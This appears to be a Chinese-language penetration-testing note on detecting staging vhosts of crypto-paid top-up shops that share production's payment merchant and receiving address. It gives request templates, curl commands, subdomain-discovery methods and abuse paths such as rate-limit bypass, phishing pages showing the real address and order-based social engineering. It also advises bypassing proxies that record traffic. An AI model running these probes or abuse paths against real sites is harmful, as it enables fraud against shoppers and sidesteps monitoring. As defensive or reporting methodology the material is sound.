# 影子 vhost 与生产共用同一收单池：判定与影响

## 0. 一句话
「测试环境」域名不等于隔离：独立库 + 独立 order_token 签名密钥，仍可能把订单写进**生产同
一个第三方支付商户/同一条链上收币地址**。此时它就是生产收单池的影子入口（不受生产侧
IP 限流/封禁约束），且受害者核对收款地址无法分辨真假。

## 1. 适用面 / 前置
- 目标形态：自研代充/虚拟商品站（Next.js 等）+ 第三方加密收款网关（BEpusdt、易支付、
  xunhupay、Cryptomus 等），存在 staging / pre / dev / gray / beta 等未公开 vhost。
- staging 侧建单零鉴权（匿名 POST /api/v1/orders 类），生产侧同样。
- 网关提供零凭据订单查询：BEpusdt `POST /api/v1/pay/info` 只需 `trade_id`（见 kb#27823）。
- 证据采集纪律：直连、串行、不付款、每侧只建 1 笔对照单，不压测。

## 2. 五步对照流程（缺一步就可能误判）

### 步骤 1：staging 侧建单
```
POST /api/v1/orders HTTP/2
Host: <STAGING_HOST>
Content-Type: application/json

{"product_slug":"<SKU>","email":"<YOU>@example.com","quantity":1,
 "payment_method":"usdt","trade_type":"usdt.bep20"}
```
期望 `HTTP 201`，body 形如：
```json
{"code":201,"data":{"order":{"trade_no":"GG...","state":"pending","amount":"<AMT>",
 "payment_url":"https://<PAY_HOST>/pay/checkout/<GW_TRADE_ID>","trade_type":"usdt.bep20",
 "variant_id":<N>},"order_token":"<JWT>"}}
```
关键：`payment_url` 的 host 是否就是生产在用的那个支付网关。若是 → 立即进入步骤 2。

### 步骤 2：零凭据读该单的收款信息（决定性一步）
```
POST /api/v1/pay/info HTTP/2
Host: <PAY_HOST>
Content-Type: application/json

{"trade_id":"<GW_TRADE_ID>"}
```
期望 200，返回 `data.token`（链上收币地址）、`data.money`、`data.actual_amount`、
`data.network.network`、`data.redirect_url`。

### 步骤 3：生产侧同参数对照单
同一 SKU、同一 `trade_type`，在生产域再建 1 笔，重复步骤 2。注意 `redirect_url` 应分别
回跳各自域名。

### 步骤 4：判据
| 观察 | 结论 |
|---|---|
| 两笔的 `data.token`（收币地址）**逐字符相同** | 同一收单商户、同一收款地址 → 同收单池 |
| `redirect_url` 分别回跳 staging / 生产 | 订单归属各自的站 |
| `order_id` 前缀（如 GG 开头）一致、编号连续 | 同一网关的同一订单序列（旁证） |
| 金额档位相同 | 同一 SKU 定价表（旁证，勿单独使用） |

### 步骤 5：必做负对照，排除「其实是同一实例」
```
GET /api/v1/orders/<STAGING_trade_no> HTTP/2
Host: <PROD_HOST>
Authorization: Bearer <STAGING_order_token>      -> 期望 401 UNAUTHORIZED
```
反向（生产 order_token → staging 单）也应 401；而各自 token 打自有单应为 200。
再加一条只读对照：
```
GET /api/v1/products   （两侧同接口）
```
本目标实测 product id：staging = 67,68,236,70,71,74,115,116,77,78；
生产 = 45,46,1127,48,49,52,915,916,55,56；同 slug 的 `variant_id` staging=18 / 生产=1。
→ 两套独立商品库，**不是**同一实例的别名域。

## 3. 反向教训：什么不能当同源判据
- 前端 chunk md5 相同 ❌（本目标两侧 `3qovk42vgfuem.js` md5 完全一致）
- 商品 slug 相同 ❌（id/variant_id 两套）
- buildId 各自存在 ❌（只能说明两个部署，不能说明数据面关系）
- 页面文案/模板相同 ❌
唯一硬判据是**后端数据**：收款地址（同）、order_token 信任域（不同）、商品主键（不同）。

## 4. 常见失败原因
1. 走 mitm/平台代理 → 响应被改写或不录制，全阴性。必须 `--noproxy '*'`，
   python 用 `requests(trust_env=False)` / `urllib ProxyHandler({})`。
2. 目标 TLS1.3 偶发 `SSL UNEXPECTED_EOF` → 原样重试一次，属于抖动不是不可达。
3. staging 侧某通道未配置 → `502 {"error":"CHECKOUT_FAILED"}`（本目标 wechat 如此），
   换 `usdt.bep20` 再试，不要据此判定入口不可用。
4. 用 `example.com` 邮箱在某些站会被拦；本目标放行，但失败时换普通域名邮箱重试。
5. 生产侧有建单限流（本目标文档称 10 次/分钟），先把限流打满再测 staging 会浪费时间；
   影子入口的判据只需 1 笔成功建单 + 1 笔收款信息，不需要打满。

## 5. 影响边界（写报告时别越界）
成立：staging 无访问控制、无登录、建单零鉴权，订单真实进入生产共用商户与同一 USDT
地址；任何拿到该域名者都可在生产限流/封禁之外创建"真实可付款"的待付单。
可用于：① 绕开生产 IP 限流做金额锁位耗尽（业务可用性，需另测阈值，勿压测）；
② 用 staging 的 redirect_url 做钓fish落地（收款地址与真实站一致，受害者无法核对）；
③ 拿 staging 订单冒充生产订单做社会工程。
不成立：本条**不是**支付绕过 / 零元建单 / 伪造到账。金额与订单状态仍由网关与链上确认
决定，未付款就是 unpaid。若要把"到账为准"写进结论，必须另有链上或回调证据。

## 6. 资产发现路径（怎么找到这类 vhost）
- 证书 SAN / CT 日志（crt.sh `?q=%.<domain>`）捞 `staging|pre|dev|gray|beta|test` 前缀；
- 同 IP/同段 vhost oracle（Host 头变换比响应 hash）；
- 生产前端 bundle 里 grep `baseApiUrl|apiDomain|PAY_HOST`；
- 子域爆破只作为补充：本目标是"未公开但可解析"，sitemap/robots 里 0 次出现，
  robots 的 Sitemap 只指生产。

## 7. 最小可复现命令集（本次实测口径）
```bash
H_STG='https://<STAGING_HOST>'; H_PRD='https://<PROD_HOST>'; H_PAY='https://<PAY_HOST>'
J='Content-Type: application/json'
# staging 单
curl -sS -k --noproxy '*' -X POST "$H_STG/api/v1/orders" -H "$J" \
  -d '{"product_slug":"<SKU>","email":"probe@example.com","quantity":1,"payment_method":"usdt","trade_type":"usdt.bep20"}'
# 生产对照单（同 body）
curl -sS -k --noproxy '*' -X POST "$H_PRD/api/v1/orders" -H "$J" \
  -d '{"product_slug":"<SKU>","email":"prodcmp@example.com","quantity":1,"payment_method":"usdt","trade_type":"usdt.bep20"}'
# 两笔分别读收款地址并比对（token 应逐字符相同）
curl -sS -k --noproxy '*' -X POST "$H_PAY/api/v1/pay/info" -H "$J" -d '{"trade_id":"<TID_A>"}'
curl -sS -k --noproxy '*' -X POST "$H_PAY/api/v1/pay/info" -H "$J" -d '{"trade_id":"<TID_B>"}'
# 负对照：交叉 token 必须 401
curl -sS -k --noproxy '*' -H "Authorization: Bearer <TOKEN_A>" "$H_PRD/api/v1/orders/<TRADE_NO_A>" -w '\n%{http_code}\n'
```